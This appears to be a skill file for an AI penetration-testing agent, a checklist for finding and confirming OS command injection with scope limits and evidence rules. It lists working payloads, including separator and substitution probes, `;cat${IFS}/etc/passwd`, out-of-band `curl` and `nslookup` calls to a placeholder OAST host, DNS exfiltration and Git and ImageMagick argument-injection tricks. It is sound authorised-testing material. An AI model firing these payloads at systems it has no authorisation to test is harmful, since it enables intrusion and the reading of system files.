---
name: web-command-injection
description: "Invoke this skill when input reaches a shell: separators and substitution in parameters, headers and filenames, blind time-based and OOB confirmation, argument-injection through flags, and escalation to a shell with evidence."
phase: [vuln, exploit]
keywords: [command injection, rce, os command, shell]

---

# OS Command Injection

Distinguish shell injection (the input reaches a shell) from argument injection (the input reaches an exec call's argv). They need different payloads and different impact statements.

Attribution: condensed and rewritten from `SnailSploit/Claude-Red` `Skills/web/offensive-rce` (MIT).

## Boundaries

- The proof command is `id`, `whoami`, or a marker write. No reverse shells, no persistence, no data exfiltration beyond a hostname.
- Time-based probes: one request per check, repeated twice at most.
- If the injection runs in a container, do not attempt to escape it without explicit scope.

## Checklist

### 1. Find shell-reaching inputs

- Parameters that name a host, file, format, template, report or backup: `host`, `ip`, `domain`, `file`, `path`, `format`, `target`.
- Headers used by network tools: `User-Agent`, `X-Forwarded-For`, `Referer` reaching ping/traceroute/whois.
- Filenames passed to converters, image tools, compilers.
- Features: ping/telnet test, DNS lookup, PDF/thumbnail generation, backup/restore, cron-like schedulers, Git clone, package install.

### 2. Character and context probes

- Separators: `;`, `|`, `||`, `&`, `&&`, newline `%0a`.
- Substitution: `$(id)`, ``id``, `${IFS}` for spaces.
- Windows: `&`, `|`, `%COMSPEC%`, `^&`.
- Quotes and escapes: `'`, `"`, backslash; test whether the input is quoted inside a shell string.
- Whitespace filters: `${IFS}`, `%09`, `{cat,/etc/passwd}`.

### 3. Blind confirmation

- Time: `;sleep 5`, `|ping -c 5 127.0.0.1`, `& timeout /t 5`.
- OOB: `;curl OAST_DOMAIN`, `;nslookup $(whoami).OAST_DOMAIN`, PowerShell `iwr`.
- Output channels when the response is empty: write to a web-accessible path, or exfiltrate through DNS.

### 4. Argument injection

- Input lands in argv, not a shell: `--output=/tmp/x`, `-o`, `--config`, `--proxy`.
- Git: `--upload-pack=id`, `ext::sh -c ...` protocol abuse.
- Curl/wget style tools: `-o` writes, `--config` reads local files.
- ImageMagick: `msl:`, `ephemeral:`, `label:@file`.

### 5. Escalate carefully

- Identify the user and container: `id`, `hostname`, `cat /proc/1/cgroup`.
- Check egress and internal reach only to the extent the engagement allows.
- Record the exact command string and its output.

## Reference

| Context | Payload |
|---|---|
| Linux shell | `;id`, `|id`, `$(id)`, ``id`` |
| Space filter | `;cat${IFS}/etc/passwd` |
| Blind time | `;sleep 5` |
| OOB | `;curl http://OAST_DOMAIN/` |
| Windows | `& whoami`, `| whoami` |
| Argument | `--upload-pack=id` |

## Evidence gate

- The request that carried the payload, the command executed, and its output (or the timing/OAST proof).
- State the execution context (user, host, container) from `id` and `hostname`.
- Separate "shell injection" from "argument injection" in the finding title.

## Stop conditions

- Every separator is filtered and no OOB egress exists: record the filter behaviour and stop.
- The command runs but returns nothing and has no side channel: report blind command execution with the timing evidence only.
